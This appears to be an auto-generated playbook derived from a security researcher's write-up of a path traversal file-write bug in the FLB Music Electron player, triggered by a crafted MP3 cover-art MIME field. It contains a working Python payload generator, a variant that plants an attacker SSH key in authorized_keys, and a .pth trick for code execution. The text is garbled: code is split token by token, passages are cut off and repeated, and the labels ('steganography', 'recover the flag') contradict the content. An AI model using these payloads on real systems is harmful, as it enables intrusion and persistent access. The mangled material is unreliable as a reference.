# Exploiting an Arbitrary File Write via MIME Type Misparsing (CVE-2026-101036)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C110F5C419F73EDA`
> Repository: url/allannjuguna-github-io-7a529658a8
> Original path: https://allannjuguna.github.io/blog/flb_music/flb_music_player/
> Source: https://allannjuguna.github.io/blog/flb_music/flb_music_player/
> License: not stated
> Validation: unverified
> Verification: imported
> Category: steganography

**Category:** `steganography`
**Subcategory:** `lsb_extraction`
**Platform:** Unknown
**Difficulty:** 

## Description

FLB Music is an open-source music player created using Vue JS and packaged as an electron application that works in Windows, Mac and Linux. The music player offers a ton of features you expect in a music player and I would recommend you give it a shot. It operates in a very simple way, you add a folder with your music, and the application scans and adds your music to the collection. During my use case , I mostly dealt with MP3 files since there are the most common format for audio files. MP3 stands for MPEG-1 Audio Layer 3. It is a widely used digital audio compression format that reduces file size while maintaining high-quality sound. Some MP3 files have metadata information embedded in the

## Concept

We note that we can control tags.image.mime which is not sanitized. The app trusts the MIME type from the MP3 file to be a simple image format like image/png, but an attacker can inject ../ sequences into it. The .replace(/image\//g, '') only removes the literal word image/ and leaves everything else including path traversal characters untouched. The result is then passed to path.join(), which resolves ../ segments during normalization, allowing an attacker to write files anywhere on the file system. For example, assume, we set a mime type of image/png/../../../../../tmp/pwned, the application: Reads the ID3 structure for an mp3 file e.g song.mp3 and parses it. Extracts the MIME type e.g (im

## Objective

Reproduce the documented solution for Exploiting an Arbitrary File Write via MIME Type Misparsing (CVE-2026-101036) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Introduction
- Source Code Analysis
- Source Code Analysis (command 2)
- Root Cause

## Tools

python, file, exiftool

## Phases

### analysis: Introduction

FLB Music is an open-source music player created using Vue JS and packaged as an electron application that works in Windows, Mac and Linux. The music player offers a ton of features you expect in a music player and I would recommend you give it a shot. It operates in a very simple way, you add a folder with your music, and the application scans and adds your music to the collection. During my use case , I mostly dealt with MP3 files since there are the most common format for audio files. MP3 sta

```c
$ 
exiftool
 
/
tmp
/
test
.
mp3
     

ExifTool
 
Version
 
Number
         : 
12.40

File
 
Name
                       : 
test
.
mp3

Directory
                       : 
/
tmp

File
 
Size
                       : 
2.7
 
MiB

File
 
Modification
 
Date
/
Time
     : 
2026
:
07
:
23
 
15
:
49
:
59
+
03
:
00

File
 
Access
 
Date
/
Time
           : 
2026
:
07
:
23
 
15
:
49
:
59
+
03
:
00

File
 
Inode
 
Change
 
Date
/
Time
     : 
2026
:
07
:
23
 
15
:
49
:
59
+
03
:
00

File
 
Permissions
                : 
-
rwxrwxr
-
x

File
 
Type
                       : 
MP3

File
 
Type
 
Extension
             : 
mp3

MIME
 
Type
                       : 
audio
/
mpeg

ID3
 
Size
                        : 
114015

Title
                           : 
Never
 
Gonna
 
Give
 
You
 
Up

Length
                          : 
170
 
s

Album
                           : 
Never
 
Gonna
 
Give
 
You
 
Up

Picture
 
MIME
 
Type
               : 
image
/
png

Picture
 
Type
                    : 
Front
 
Cover

Picture
 
Description
             : 
attached
 
picture

Picture
                         : (
Binary
 
data
 
113308
 
bytes
, 
use
 
-
b
 
option
 
to
 
extract
)

User
 
Defined
 
URL
                : (
MP3
-
META
 
Front
 
Cover
 
URL
) 
https
:
//i.ytimg.com/vi_webp/kfD6mSH4dCo/default.webp

Size
                            : 
2708782
```

### exploitation: Source Code Analysis

While looking at the code base for this Music Player, I came across the file /src/main/core/createParsedTrack.ts, that contains a function which extracts the metadata from an MP3 file. Looking at the code, we can see that the application extracts metadata from the file, builds a path to store the album art(albumArtPath), extracts the image data and saves it to the albumArtPath Basically, the application: Reads the ID3 structure for an mp3 file e.g song.mp3 and parses it. Extracts the MIME type e

```javascript
export
 
function
 
createParsedTrack
(
fileLocation
:
 
string
) {

			.....
SNIP
....

			
console
.
error
(
error
.
message
);

        
NodeID3
.
read
(
fileLocation
, 
async
 (
err
:
 
any
, 
tags
:
 
any
) => {

          
if
 (
tags
 
&&
 
tags
.
image
 
&&
 
tags
.
image
.
imageBuffer
) {  
// tags.image is a structure that stores the image mime(tags.image.mime) and the imagedata (tags.image.imageBuffer)

            
tags
.
image
.
mime
 
=
 
tags
.
image
.
mime

              
?
 
tags
.
image
.
mime
.
replace
(
/image\//g
, 
''
)

              
:
 
'jpg'
;

            
const
 
albumArtPath
 
=
 
path
.
join
(

              
paths
.
albumArtFolder
,

              
`
${
removeMIME
(
track
.
fileName
)
}
.
${
tags
.
image
.
mime
}
`

            );

            
writeImageBuffer
(
tags
.
image
.
imageBuffer
, 
albumArtPath
);

            
track
.
albumArt
 
=
 
albumArtPath
;

          }

          
track
.
title
 
=
 
tags
.
title
;

          
track
.
extractedTitle
 
=
 
extractTitleAndArtist
(
track
.
fileName
).
title
;

          
track
.
artist
 
=
 
tags
.
artist
;

          
track
.
extractedArtist
 
=
 
extractTitleAndArtist
(
track
.
fileName
).
artist
;

          
track
.
album
 
=
 
tags
.
album
 
||
 
'unknown'
;

          
track
.
defaultTitle
 
=

            
track
.
title
 
||
 
track
.
extractedTitle
 
||
 
track
.
fileName
;

          
track
.
defaultArtist
 
=
 
track
.
artist
 
||
 
track
.
extractedArtist
;

          
track
.
duration
 
=
 
"0:00"

          
fs
.
stat
(
track
.
fileLocation
, (
err
, 
stats
) => {

            
track
.
dateAdded
 
=
 
stats
.
ctimeMs
;

          });

          
fileTracker
.
addFile
(
track
);

          
resolve
(
track
);

        });

      }

    })();
```

**Expected:** The result is ~/.

### exploitation: Source Code Analysis (command 2)

While looking at the code base for this Music Player, I came across the file /src/main/core/createParsedTrack.ts, that contains a function which extracts the metadata from an MP3 file. Looking at the code, we can see that the application extracts metadata from the file, builds a path to store the album art(albumArtPath), extracts the image data and saves it to the albumArtPath Basically, the application: Reads the ID3 structure for an mp3 file e.g song.mp3 and parses it. Extracts the MIME type e

```javascript
if
 (
tags
 
&&
 
tags
.
image
 
&&
 
tags
.
image
.
imageBuffer
) {

            
tags
.
image
.
mime
 
=
 
tags
.
image
.
mime

              
?
 
tags
.
image
.
mime
.
replace
(
/image\//g
, 
''
)

              
:
 
'jpg'
;

            
const
 
albumArtPath
 
=
 
path
.
join
(

              
paths
.
albumArtFolder
,

              
`
${
removeMIME
(
track
.
fileName
)
}
.
${
tags
.
image
.
mime
}
`

            );
```

**Expected:** The result is ~/.

### analysis: Root Cause

We note that we can control tags.image.mime which is not sanitized. The app trusts the MIME type from the MP3 file to be a simple image format like image/png, but an attacker can inject ../ sequences into it. The .replace(/image\//g, '') only removes the literal word image/ and leaves everything else including path traversal characters untouched. The result is then passed to path.join(), which resolves ../ segments during normalization, allowing an attacker to write files anywhere on the file sy

```javascript
if
 (
tags
 
&&
 
tags
.
image
 
&&
 
tags
.
image
.
imageBuffer
) {

            
tags
.
image
.
mime
 
=
 
tags
.
image
.
mime

              
?
 
tags
.
image
.
mime
.
replace
(
/image\//g
, 
''
) 
// user controlled, leading to path traversal

              
:
 
'jpg'
;

            
const
 
albumArtPath
 
=
 
path
.
join
(

              
paths
.
albumArtFolder
,

              
`
${
removeMIME
(
track
.
fileName
)
}
.
${
tags
.
image
.
mime
}
`

            );
```

**Expected:** The result is then passed to path.

### analysis: Root Cause (command 2)

We note that we can control tags.image.mime which is not sanitized. The app trusts the MIME type from the MP3 file to be a simple image format like image/png, but an attacker can inject ../ sequences into it. The .replace(/image\//g, '') only removes the literal word image/ and leaves everything else including path traversal characters untouched. The result is then passed to path.join(), which resolves ../ segments during normalization, allowing an attacker to write files anywhere on the file sy

```javascript
import
 { 
app
 } 
from
 
"electron"
;

import
 
fs
 
from
 
'fs'

import
 
path
 
from
 
"path"
;

const
 
APP_DATA_FOLDER
 
=
 
app
.
getPath
(
"userData"
); 
// ~/.config/FLB Music

const
 
ALBUM_ART_FOLDER
 
=
 
path
.
join
(
APP_DATA_FOLDER
, 
'Album Art'
) 
// Linux: ~/.config/FLB Music/Album Art

const
 
ARTIST_PICTURE_FOLDER
 
=
 
path
.
join
(
APP_DATA_FOLDER
, 
'Artist Pictures'
)

const
 
MUSIC_FOLDER
 
=
 
path
.
join
(
require
(
"os"
).
homedir
(), 
"Music"
);

const
 
FLBING_FOLDER
 
=
 
path
.
join
(
MUSIC_FOLDER
, 
'FLBing'
)
```

**Expected:** The result is then passed to path.

### analysis: Confirming the Vulnerability

To exploit the vulnerability, we first need to understand the structure of an APIC Frame. The APIC (Attached Picture) frame is an ID3v2 metadata frame defined in the ID3v2.3 and ID3v2.4 specifications. Its primary purpose is to embed cover art (album art) directly inside an audio file, so media players can display the artwork without needing external image files. Legitimate MP3 files contain APIC frames with: MIME type = image/jpeg or image/png Picture type = 0x03 (Cover front) Picture data = Th

```python
from
 
mutagen.id3
 
import
 
ID3
, 
APIC

def
 
create_payload
(
filepath
=
'/dev/shm/hacked'
,
content
=
'yayhacked'
):

	
mime
=
f
'image/png/../../../../../../../../../../../../../../
{
filepath
}
'

	
print
(
f
'[*] Targeting filepath : 
{
filepath
}
'
)

	

	
audio
 
=
 
ID3
() 
# instantiate an empty ID3 tag

	

	
picture_data
 
=
 
content
.
encode
()

	
# malicious structure

	
audio
.
add
(
APIC
(

	    
encoding
=
3
,  
# set encoding to UTF-8

	    
mime
=
mime
, 

	    
type
=
3
,  
# front cover image

	    
desc
=
'Cover Art'
,

	    
data
=
picture_data
 
# malicious data

	))

	
audio
.
save
(
'/tmp/loot/payload.mp3'
)

create_payload
()
```

### analysis: Confirming the Vulnerability (command 2)

To exploit the vulnerability, we first need to understand the structure of an APIC Frame. The APIC (Attached Picture) frame is an ID3v2 metadata frame defined in the ID3v2.3 and ID3v2.4 specifications. Its primary purpose is to embed cover art (album art) directly inside an audio file, so media players can display the artwork without needing external image files. Legitimate MP3 files contain APIC frames with: MIME type = image/jpeg or image/png Picture type = 0x03 (Cover front) Picture data = Th

```c
$ 
xxd
 
/
tmp
/
loot
/
payload
.
mp3
 
|
 
more
   

00000000
:
 
4944
 
3304
 
0000
 
0000
 
0863
 
4150
 
4943
 
0000
  
ID3
......
cAPIC
..

00000010
:
 
005
9
 
0000
 
036
9
 
6
d61
 
6765
 
2f
70
 
6e67
 
2f
2
e
  .
Y
...
image
/
png
/
.

00000020
:
 
2e2
f
 
2e2
e
 
2f
2
e
 
2e2
f
 
2e2
e
 
2f
2
e
 
2e2
f
 
2e2
e
  .
/
..
/
..
/
..
/
..
/
..

00000030
:
 
2f
2
e
 
2e2
f
 
2e2
e
 
2f
2
e
 
2e2
f
 
2e2
e
 
2f
2
e
 
2e2
f
  
/
..
/
..
/
..
/
..
/
..
/

00000040
:
 
2e2
e
 
2f
2
e
 
2e2
f
 
2e2
e
 
2f2f
 
6465
 
762f
 
7368
  ..
/
..
/
..
//dev/sh

00000050
:
 
6
d2f
 
6861
 
636
b
 
6564
 
0003
 
436f
 
7665
 
7220
  
m
/
hacked
..
Cover
 

00000060
:
 
4172
 
7400
 
7961
 
7968
 
6163
 
6
b65
 
6400
 
0000
  
Art
.
yayhacked
...

00000070
:
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
  ................

000000
80
:
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
  ................

000000
90
:
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
  ................

000000
a0
: 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
  ................

000000
b0
: 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
  ................

000000
c0
: 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
  ................

000000
d0
: 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
 
0000
  ................
```

### analysis: Confirming the Vulnerability (command 3)

To exploit the vulnerability, we first need to understand the structure of an APIC Frame. The APIC (Attached Picture) frame is an ID3v2 metadata frame defined in the ID3v2.3 and ID3v2.4 specifications. Its primary purpose is to embed cover art (album art) directly inside an audio file, so media players can display the artwork without needing external image files. Legitimate MP3 files contain APIC frames with: MIME type = image/jpeg or image/png Picture type = 0x03 (Cover front) Picture data = Th

```bash
exiftool /tmp/loot/payload.mp3

ExifTool Version Number         : 12.40

File Name                       : payload.mp3

Directory                       : /tmp/loot

File Size                       :
1133
 bytes

File Modification Date/Time     : 2026:07:24 12:13:39+03:00

File Access Date/Time           : 2026:07:24 12:13:50+03:00

File Inode Change Date/Time     : 2026:07:24 12:13:39+03:00

File Permissions                : -rw-rw-r--

File Type                       : MP3

File Type Extension             : mp3

MIME Type                       : audio/mpeg

ID3 Size                        :
1133

Picture MIME Type               : image/png/../../../../../../../../../../../../../..//dev/shm/hacked

Picture Type                    : Front Cover

Picture Description             : Cover Art

Picture                         :
(
Binary data
9
 bytes, use -b option to extract
)
```

### analysis: Writing an SSH Key

Let’s look at the first approach, here we will keep it simple and go with writing an SSH key. First things first, we can create an SSH key pair. Create a new malicious MP3 file with the SSH key content and path Unload and load the folder again. Checking the ssh public key, we can see that it was overwritten. With our private key, we can now login to the machine. But there is a problem with this approach, we would need to know the username we are targeting which lowers the success rate of our exp

```python
from
 
mutagen.id3
 
import
 
ID3
, 
APIC

def
 
create_payload
(
filepath
=
'/dev/shm/hacked'
,
content
=
'yayhacked'
):

	
mime
=
f
'image/png/../../../../../../../../../../../../../../
{
filepath
}
'

	
print
(
f
'[*] Targeting filepath : 
{
filepath
}
'
)

	

	
audio
 
=
 
ID3
() 
# instantiate an empty ID3 tag

	

	
picture_data
 
=
 
content
.
encode
()

	
# malicious structure

	
audio
.
add
(
APIC
(

	    
encoding
=
3
,  
# set encoding to UTF-8

	    
mime
=
mime
, 

	    
type
=
3
,  
# front cover image

	    
desc
=
'Cover Art'
,

	    
data
=
picture_data
 
# malicious data

	))

	
audio
.
save
(
'/tmp/loot/payload.mp3'
)

ssh_key
=
'''ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCcJ9oJWWDF5jo+yLSBMxtTwIKNucjigniA8MGNKDSMF8zbOcmNEKOGfx8YiTHaNRMM9z/f1xyrW8I1Z1xXUqJVE0dXncWl593k30u+1O4riF48UaWlHJseXo5WMPvgz5sE0vvJwfcnANWKuoAvu1ZuZ01A4wQ7Yy6NnZAya8BU8LtrQCpC142FAOeNMMjDd4e54i2HUC7TNwhi9p2hY8CzKHeZofH1tG4SbLtNgl4wK6ZwZMj5yB0v1TJC5349KRe77GzASnJLoaePo+dvhaXUpM8qAThMofTqwkVR5ROfq8NP5kwyAg/J0x8uZ7tqMkmjURUD+pz9DGg0nOirt893TAVoi2PbAz/AgJy34LD4kxruyeLdn8QNsE6Hn6skb1KpJINw7P/DQLvEpG5VWPpUbPJyuTDL9y9pVOXWmgn4VFkupP3tGQ+A3sMPidftyFSi6fh0rurCWp+Qu9VPJ34bt0xXJGjFG+EmK9KjiZe7OgXgsv/Yw0CSWBHWhI9pWck= attacker@evil.com'''

ssh_key_location
=
'/home/zerofrost/.ssh/authorized_keys'

create_payload
(
filepath
=
ssh_key_location
,
content
=
ssh_key
)
```

### exploitation: Improving our Exploit with a Relative Write

To improve the success rate of our exploit, we can first utilize a relative write rather than an absolute one, this solves our first problem. To solve the second challenge, we can use python .pth files. A .pth file is a plain text file that you place in your site-packages directory. When Python starts up, it parses the content of each .pth, line by line. Every python code in the .pth will be executed when python starts up. We can check our site-packages directory using the following python code.

```c
>>>
 
import
 
sys

>>>
 

>>>
 
for
 
path
 
in
 
sys
.
path
:

...     
print
(
path
)

... 

/
usr
/
lib
/
python310
.
zip

/
usr
/
lib
/
python3
.10

/
usr
/
lib
/
python3
.10
/
lib
-
dynload

/
home
/
zerofrost
/
.
local
/
lib
/
python3
.10
/
site
-
packages

__editable__
.
apklens
-
0.1.0
.
finder
.
__path_hook__

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
LinkFinder
-
1.0
-
py3
.10
.
egg

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
kyubi
-
0.1.0
-
py3
.10
.
egg

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
pyfiglet
-
0.8
.
post1
-
py3
.10
.
egg

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
colorterm
-
0.3
-
py3
.10
.
egg

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
argparse
-
1.4.0
-
py3
.10
.
egg

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
ghauri
-
1.1.9
-
py3
.10
.
egg

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
tldextract
-
3.4.0
-
py3
.10
.
egg

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
requests_file
-
1.5.1
-
py3
.10
.
egg

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
sstv
-
0.1
-
py3
.10
.
egg

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
PySoundFile
-
0.9.0
.
post1
-
py3
.10
.
egg

/
usr
/
local
/
lib
/
python3
.10
/
dist
-
packages
/
pycparser
-
2.22
-
py3
.10
.
egg

/
usr
/
lib
/
python3
/
dist
-
packages
```

### exploitation: Improving our Exploit with a Relative Write (command 2)

To improve the success rate of our exploit, we can first utilize a relative write rather than an absolute one, this solves our first problem. To solve the second challenge, we can use python .pth files. A .pth file is a plain text file that you place in your site-packages directory. When Python starts up, it parses the content of each .pth, line by line. Every python code in the .pth will be executed when python starts up. We can check our site-packages directory using the following python code.

```python
import
 
time
;
open
(
'/tmp/pwned'
,
'w'
)
.
write
(
'This works!!!!'
);
time
.
sleep
(
30
)
```

### exploitation: Improving our Exploit with a Relative Write (command 3)

To improve the success rate of our exploit, we can first utilize a relative write rather than an absolute one, this solves our first problem. To solve the second challenge, we can use python .pth files. A .pth file is a plain text file that you place in your site-packages directory. When Python starts up, it parses the content of each .pth, line by line. Every python code in the .pth will be executed when python starts up. We can check our site-packages directory using the following python code.

```c
$ 
cat
 
~/
.
local
/
lib
/
python3
.10
/
site
-
packages
/
test_path
.
pth

import
 
time
;
open
('
/
tmp
/
pwned
','
w
').
write
('
This
 
works
!!!!
');
time
.
sleep
(
30
)

$ 
cat
 
/
tmp
/
pwned
                                                       

cat
: 
/
tmp
/
pwned
: 
No
 
such
 
file
 
or
 
directory
```

## Source

- Repository: `url/allannjuguna-github-io-7a529658a8`
- Path: `https://allannjuguna.github.io/blog/flb_music/flb_music_player/`
- Commit: ``
- URL: https://allannjuguna.github.io/blog/flb_music/flb_music_player/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
